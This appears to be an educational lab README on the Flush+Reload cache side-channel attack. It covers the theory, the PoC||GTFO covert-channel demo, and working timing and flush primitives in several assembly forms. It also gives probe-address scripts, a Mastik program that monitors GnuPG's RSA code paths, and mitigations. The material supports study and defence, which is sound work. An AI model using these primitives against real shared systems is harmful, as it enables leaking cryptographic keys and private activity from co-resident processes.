# Flush+Reload

> The entry point for the whole project. Flush+Reload is the cleanest cache side
> channel to learn: one line of memory, two timed operations, no cache-set modeling.
> Get this one in your fingers and every later attack reuses the same reflexes.

This lab builds the technique up in layers:

1. [Why it's called "Flush+Reload"](#1-why-its-called-flushreload)
2. [How it works](#2-how-it-works)
3. [The covert channel, step by step (PoC‖GTFO 14:04)](#3-the-covert-channel-step-by-step)
4. [Code: the measurement primitive](#4-code-the-measurement-primitive)
5. [`clflush` in depth, and the primitive in Intel syntax](#5-clflush-in-depth-and-the-primitive-in-intel-syntax)
6. [Code: finding the probe addresses](#6-code-finding-the-probe-addresses)
7. [Doing it with Mastik instead](#7-doing-it-with-mastik)
8. [Mitigations](#8-mitigations)
9. [References](#9-references)

---

## 1. Why it's called "Flush+Reload"

The name is literally the two steps the attacker performs on one memory line, in a
loop:

- **Flush** — evict a chosen cache line with the `clflush` instruction, so you know
  it is *not* in any cache level right now.
- **Reload** — some time later, read that same line and measure how long the read
  takes. A **fast** reload means something *else* brought the line back into the
  cache in the meantime (a cache hit); a **slow** reload means nobody touched it (a
  cache miss, served from DRAM).

So the technique is "flush the line, let the victim run, reload and time it." The
timing of the reload is the entire signal. The attacker never reads the victim's
data directly — it only learns *whether the victim accessed a line*, which on real
code is often enough to recover secrets (key bits, which page was opened, which
function ran).

The technique was introduced by **Yuval Yarom and Katrina Falkner** at USENIX
Security 2014 (see the paper summary in
[`references/articles/Flush+Reload/`](../../../references/articles/Flush+Reload/)).

## 2. How it works

Flush+Reload stands on three facts about modern Intel CPUs:

1. **Shared memory is shared physically.** When two processes map the same binary or
   shared library, the OS does not keep two copies — it points both page tables at
   the *same* physical pages (read-only). Shared libraries, deduplicated pages (KSM),
   and `mmap`'d files all qualify. The attacker needs read access to a page the
   victim also uses; that is the usual case for any `libcrypto`, `libgcrypt`, etc.

2. **`clflush` reaches every cache level.** On Intel, `clflush` on a line flushes it
   out of the whole cache hierarchy, including the shared Last-Level Cache (LLC), not
   just the attacker's private L1/L2. Because the attacker and victim share the
   physical line, the attacker's flush also removes the victim's cached copy.

3. **The LLC is inclusive and shared across cores.** Anything in a core's private
   caches must also be in the LLC, and the LLC is shared by all cores on the socket.
   So the attacker on core 0 can observe cache activity caused by the victim on
   core 1. This is what makes Flush+Reload work **cross-core** and even **cross-VM**.

The reload timing is a two-valued channel: below a threshold (say, ~100 cycles) the
line was a hit → the victim used it; above the threshold it was a miss → the victim
did not. Choosing that threshold for your machine is most of the practical work.

## 3. The covert channel, step by step

The gentlest way to *see* the channel is Taylor Hornby's demo in **PoC‖GTFO 14:04,
"Flush+Reload"**, which turns the side channel into a deliberate covert channel
between two processes owned by two different users.

The cast:

- **Sally the Sender** runs a binary with 27 tiny functions — one per letter A–Z plus
  space. To "send" a character, Sally just *calls the function* for that letter. No
  system calls, no sockets, no shared writable memory. She is only executing code.
- **Robert the Receiver** maps *the same binary* (so the 27 functions sit on shared
  physical pages) and, in a tight loop, runs Flush+Reload on all 27 probe addresses.
  When one of them reloads fast, Robert knows Sally just executed that letter's code.

> "It's an eerie feeling to see one process send a message to another even though all
> they're doing is reading from memory." — Taylor Hornby

Running it sends `THE QUICK BROWN FOX JUMPS OVER THE LAZY DOG` from one terminal to
another, decoded purely from reload timings:

```
T|H|E|_|Q|U|I|C|K|_|_|B|B|R|O|W|N|_|F|O|X|_|J|U|M|P|S|_|O|V|E|R|_|T|H|E|_|L|A|Z|Y|_|D|O|G|
```

Note the doubled `B` — the raw channel is noisy, which is itself a good lesson:
real attacks spend most of their effort on synchronization and noise reduction, not
on the flush/reload itself.

## 4. Code: the measurement primitive

This is the heart of Robert's spy — time a read from an address, then flush it.
Verbatim from the article (x86, AT&T inline asm):

```c
__attribute__((always_inline))
inline unsigned long probe(char *adrs) {
  volatile unsigned long time;
  asm __volatile__(
      "mfence             \n"
      "lfence             \n"
      "rdtsc              \n"
      "lfence             \n"
      "movl %%eax, %%esi  \n"
      "movl (%1), %%eax   \n"
      "lfence             \n"
      "rdtsc              \n"
      "subl %%esi, %%eax  \n"
      "clflush 0(%1)      \n"
      : "=a" (time)
      : "c" (adrs)
      : "%esi", "%edx");
  return time;
}
```

Reading it line by line explains every fence:

- `mfence` / `lfence` before the first `rdtsc` — serialize so the timestamp is taken
  *before* the load, not reordered around it.
- `rdtsc` → `movl %%eax, %%esi` — read the cycle counter and stash the low 32 bits.
- `movl (%1), %%eax` — **the reload**: the actual access whose latency we measure.
- `lfence` → `rdtsc` — make sure the load retired before the second timestamp.
- `subl %%esi, %%eax` — `time = end - start`, the access latency in cycles.
- `clflush 0(%1)` — **the flush**: evict the line again so the next round starts
  clean. (This is why one `probe()` call is a full flush+reload cycle.)

On Sally's side, the trick that makes the probe sites cleanly distinguishable is
**padding each one into its own page frame**, so prefetching of neighboring lines
doesn't blur one letter into the next:

```c
// We surround the probe sites with padding. This makes sure they're in
// different page frames which reduces noise from prefetching, etc.
unsigned int padding = 0;
#define PADDING_A padding += 1;
#define PADDING_B PADDING_A PADDING_A
/* ... PADDING_C .. PADDING_K, each doubling the previous ... */
#define PADDING   PADDING_K PADDING_K

// The probe sites will be call instructions to this empty function. It
// doesn't have to be a call instruction; it's just easy to grep for.
void null() {}
#define PROBE null();

// One probe site for each letter of the alphabet and space.
void A() { PADDING PROBE PADDING }
void B() { PADDING PROBE PADDING }
/* ... through Z and SP ... */
```

To send a character, `main()` just dispatches to the matching function
(`case 'a': A(); break;` …). Executing `A()` runs the `call null` at A's probe site,
pulling that line into the cache — exactly what Robert is watching for.

## 5. `clflush` in depth, and the primitive in Intel syntax

The article's `probe()` above is written in AT&T syntax (GCC's default). This section
looks closer at the instruction that powers the whole technique, then rewrites the
primitive in Intel syntax — both as standalone assembly and as inline asm.

### What `clflush` actually does

`clflush` (Cache Line Flush) **invalidates the cache line containing a given address
from every level of the cache hierarchy** (L1, L2, LLC) **on every core**. If the
line is dirty, it is written back to RAM before being invalidated.

- **It operates on whole cache lines** (64 bytes on x86). You pass any address; the
  entire line containing it is evicted.
- **It is unprivileged** — any user-mode process can flush any address mapped in its
  own address space. That is exactly what makes Flush+Reload possible without any
  special permissions: you can "reset" the cache state of a shared read-only page.
- **It is coherent across cores**: the coherence protocol removes the line from all
  cores' caches, not just the flushing core's. This is fact #2 from section 2.
- **It is weakly ordered**: `clflush` is only ordered against writes, other
  `clflush`es, and `mfence`. Timing code therefore needs fences (`mfence`, `lfence`)
  around it — which is why the article's `probe()` is half fences.

Related instructions:

| Instruction | Difference |
|---|---|
| `clflushopt` | Optimized variant with even weaker ordering → higher throughput when flushing many lines; needs `sfence` to order |
| `clwb` | Writes a dirty line back to RAM **but may keep it cached** (meant for persistent memory, useless for attacks) |

### The primitive in pure Intel assembly (NASM)

```nasm
; nasm -f elf64
; uint64_t reload_time(void *p)  — RDI = p, return in RAX
reload_time:
    mfence
    rdtscp                  ; EDX:EAX = TSC, ECX = aux
    shl     rdx, 32
    or      rax, rdx
    mov     r8, rax         ; r8 = start

    mov     al, byte [rdi]  ; the measured access

    rdtscp
    shl     rdx, 32
    or      rax, rdx
    lfence

    sub     rax, r8         ; rax = end - start
    ret

; void flush(void *p) — RDI = p
flush:
    clflush [rdi]
    mfence
    ret
```

### The same as Intel-syntax inline asm in C

```c
// Compile with: gcc -masm=intel ...
static inline void flush(void *p) {
    asm volatile("clflush [%0]" : : "r"(p) : "memory");
}

static inline uint64_t reload_time(volatile char *p) {
    uint64_t delta;
    asm volatile(
        "mfence\n\t"
        "rdtscp\n\t"
        "shl rdx, 32\n\t"
        "or  rax, rdx\n\t"
        "mov r8, rax\n\t"
        "mov al, byte ptr [%1]\n\t"
        "rdtscp\n\t"
        "shl rdx, 32\n\t"
        "or  rax, rdx\n\t"
        "lfence\n\t"
        "sub rax, r8\n\t"
        "mov %0, rax"
        : "=r"(delta)
        : "r"(p)
        : "rax", "rcx", "rdx", "r8", "memory");
    return delta;
}
```

Or, skipping asm entirely, the portable intrinsics version (works in GCC/Clang/MSVC
without `-masm=intel`):

```c
#include <x86intrin.h>

static inline void flush(volatile char *p) {
    _mm_clflush((void *)p);
    _mm_mfence();
}

static inline uint64_t reload_time(volatile char *p) {
    unsigned aux;
    _mm_mfence();
    uint64_t start = __rdtscp(&aux);
    (void)*p;                          // the measured access
    uint64_t end = __rdtscp(&aux);
    _mm_lfence();
    return end - start;
}
```

AT&T → Intel conversion cheat sheet, using the lines above:

- **Operand order flips**: AT&T is `instr src, dst`; Intel is `instr dst, src`
  (compare `shlq $32, %rdx` with `shl rdx, 32`).
- **No sigils**: Intel drops `%` on registers and `$` on immediates.
- **Memory operands**: AT&T `0(%rdi)` becomes Intel `[rdi]` — a zero displacement is
  implicit. The access size moves from the mnemonic suffix (`movb`) into the operand
  (`byte ptr [rdi]`).
- If you don't want to compile the whole project with `-masm=intel`, you can wrap
  each block in `".intel_syntax noprefix\n\t" ... ".att_syntax prefix"`, but the
  global flag is cleaner.

### Calibrating the hit/miss threshold

The threshold is **calibrated once, offline** — not recomputed during the attack. The
first experiment on any new machine is to characterize the two distributions and find
the gap between them.

```c
// HIT timing: access first, then measure
(void)*p;
uint64_t hit = reload_time(p);

// MISS timing: flush first, then measure
flush(p);
uint64_t miss = reload_time(p);
```

Run each case a few thousand times and build a **histogram** of the results. You will
see two clusters: a tight one around the hit latency (often under ~100 cycles) and a
broader one around the miss latency (~200–400+ cycles, served from DRAM). The
threshold is any value in the empty valley between them. In practice people either
read it off the histogram or just hardcode a constant that works on the machine (the
PoC‖GTFO demo uses `-t 120`; the Spectre PoC uses a fixed cache-hit constant). That
number is what you pass as `-t` to the spy in section 6, or as `THRESHOLD` to Mastik.

**Don't over-engineer the per-measurement statistics.** The noise is one-sided —
interrupts, SMT contention, and preemption only ever make a reload *slower*, never
faster — so the clusters stay separable even raw. Real exploits do not compute a
median or percentile per probe; in the attack hot loop each probe is a single `rdtsc`
compared against the fixed threshold. Robustness comes from **repetition and voting**,
not from a clever estimator: the attack is run over the same secret many times and the
candidate that scores as a hit most often wins (this is exactly what the Spectre PoC
does per byte, and what Flush+Reload-on-crypto does by aggregating thousands of
traces). If you want a single robust latency number while characterizing a machine,
the **minimum** of many samples is the standard choice — nothing contaminates the
fastest observation downward — but that is a benchmarking convenience, not part of the
attack itself.

### A note on Apple Silicon / ARM64

`clflush` is an x86 instruction. On ARMv8 (Apple Silicon Macs included) the direct
analogue is `DC CIVAC` (*clean and invalidate by VA to point of coherency*), which is
usable from user mode when the kernel enables it (`SCTLR_EL1.UCI` — both Linux and
XNU do). There is no `rdtsc`; the generic counter is `CNTVCT_EL0`, which has much
coarser resolution — one reason ARM attacks often resort to a counting thread or
`PMCCNTR_EL0` instead.

```c
// ARM64: equivalent flush
static inline void flush_arm(void *p) {
    asm volatile("dc civac, %0" :: "r"(p) : "memory");
    asm volatile("dsb ish" ::: "memory");
}
```

For the x86 labs in this repo, run on a real x86 machine (Linux box, remote host, or
x86 VM on x86 hardware). Emulation (Rosetta 2, QEMU) does **not** preserve cache
timing behavior, so measurements taken there are meaningless.

## 6. Code: finding the probe addresses

Robert needs the virtual addresses of those 27 `call` sites. Because Sally's binary
is shared read-only, the addresses are identical in both processes. The article
scrapes them out of `objdump`:

```bash
#!/bin/bash
for letter in {A..Z}
do
  addr=$(objdump -D -M intel msg | \
    sed -n -e "/<$letter>/,\$p" | \
    grep call | head -n 1 | cut -d ':' -f 1 | tr -d ' ');
  echo -n " -p $letter:0x$addr"
done
addr=$(objdump -D -M intel msg | \
  sed -n -e "/<SP>/,\$p" | \
  grep call | head -n 1 | cut -d ':' -f 1 | tr -d ' ');
echo " -p _:0x$addr"
```

That prints ready-made arguments for the spy:

```
-pA:0x407cc5 -pB:0x416cd5 -pC:0x425ce5 -pD:0x434cf5 -pE:0x443d05 ...
```

Robert then runs the receiver against Sally's exact binary path:

```
$ ./spy -e ./msg -t 120 -s 20000 \
    -p A:0x407cc5 -p B:0x416cd5 -p C:0x425ce5 \
    ...
    -p _:0x58de65
```

- `-e` — path to Sally's binary (must be the **same** path Sally executes, so the OS
  shares the pages).
- `-t 120` — the **threshold** in cycles: a reload faster than this counts as a hit.
  Tune this per machine.
- `-s 20000` — how often (in cycles) to sweep all the probes.

The full sender/receiver sources and more advanced experiments (fingerprinting which
PDF or web page a victim opened) are in Hornby's repo:
<https://github.com/defuse/flush-reload-attacks>.

## 7. Doing it with Mastik

Hand-rolling the fences, threshold search, and re-synchronization is exactly the
"finicky, poorly documented" work that **Mastik** packages away. See the toolkit
summary in [`references/tools/Mastik/`](../../../references/tools/Mastik/). The same
Flush+Reload-on-GnuPG attack becomes a short program:

```c
char *monitor[] = { "mpih\0mul.c:85", "mpih\0mul.c:271", "mpih\0div.c:356" };
int nmonitor = sizeof(monitor) / sizeof(monitor[0]);

int main(int ac, char **av) {
    fr_t fr = fr_prepare();                       // 1. make a Flush+Reload handle

    for (int i = 0; i < nmonitor; i++) {          // 2. pick the lines to watch
        uint64_t offset = sym_getsymboloffset(av[1], monitor[i]);
        if (offset == ~0ULL) { /* symbol not found */ exit(1); }
        fr_monitor(fr, map_offset(av[1], offset));
    }

    uint16_t *res = malloc(SAMPLES * nmonitor * sizeof(uint16_t));
    bzero(res, SAMPLES * nmonitor * sizeof(uint16_t));
    fr_probe(fr, res);

    int l = fr_trace(fr, SAMPLES, res, SLOT, THRESHOLD, 500);  // 3. trace activity
    /* ... print res[] ... */
}
```

What Mastik is doing for you, mapped to the raw version above:

| Raw demo | Mastik |
|---|---|
| hand-written `probe()` with fences + `rdtsc` + `clflush` | `fr_probe()` / `fr_trace()` |
| `objdump` + `sed` to find probe addresses | `sym_getsymboloffset()` + `map_offset()` |
| picking a threshold with `-t`, sweeping with `-s` | `THRESHOLD` and `SLOT` args to `fr_trace()` |
| re-synchronizing when the OS preempts you | handled inside `fr_trace()` |

And if you don't want to write C at all, Mastik v0.02 ships **FR-trace**, a
command-line front end that mounts Flush+Reload from the shell — the natural next
step after the `objdump`/`spy` dance above.

## 8. Mitigations

No single fix; defenses sit at different layers, each with a cost.

**Hardware / microarchitecture**
- Restricting or privileging `clflush` would break the primitive, but it needs a
  hardware change and `clflush` is a legitimately useful instruction, so this is not
  realistic on existing CPUs. (The original paper notes this.)
- Cache partitioning (e.g. Intel CAT) or non-inclusive LLCs reduce cross-core leakage
  by breaking fact #3 (shared, inclusive LLC).

**OS / hypervisor**
- **Disable memory deduplication / page sharing between distrust domains.** This is
  the paper's headline recommendation: turning off KSM-style merging between VMs
  removes the shared physical line fact #1 depends on. Many cloud providers disabled
  cross-tenant dedup for exactly this reason.
- Don't co-locate mutually distrusting workloads on the same physical core/socket;
  flush noisy neighbors to separate sockets.

**Application / library**
- **Constant-time, data-oblivious code**: no secret-dependent memory addresses or
  branches, so there is no access pattern to leak. This is why modern crypto moved
  away from the square-and-multiply / table-lookup implementations that Flush+Reload
  originally broke (GnuPG's RSA, T-table AES). Scatter-gather and bitsliced
  implementations exist precisely to deny this channel.
- Flush sensitive data from cache after use where feasible (limited, costly).

The honest summary: Flush+Reload is cheap and precise, so the durable defense is
**writing code whose memory access pattern does not depend on secrets**, plus not
sharing physical pages across trust boundaries. Everything else raises the attacker's
noise floor rather than closing the channel.

## 9. References

- Yuval Yarom, Katrina Falkner. *Flush+Reload: A High-Resolution, Low-Noise, L3
  Cache Side-Channel Attack.* USENIX Security 2014.
  Summary: [`references/articles/Flush+Reload/`](../../../references/articles/Flush+Reload/).
- Taylor Hornby. *Flush+Reload.* PoC‖GTFO 14:04.
  <https://mcfp.felk.cvut.cz/publicDatasets/pocorgtfo/contents/articles/14-04.pdf> ·
  code: <https://github.com/defuse/flush-reload-attacks>
- Yuval Yarom. *Mastik: A Micro-Architectural Side-Channel Toolkit.*
  Summary: [`references/tools/Mastik/`](../../../references/tools/Mastik/).
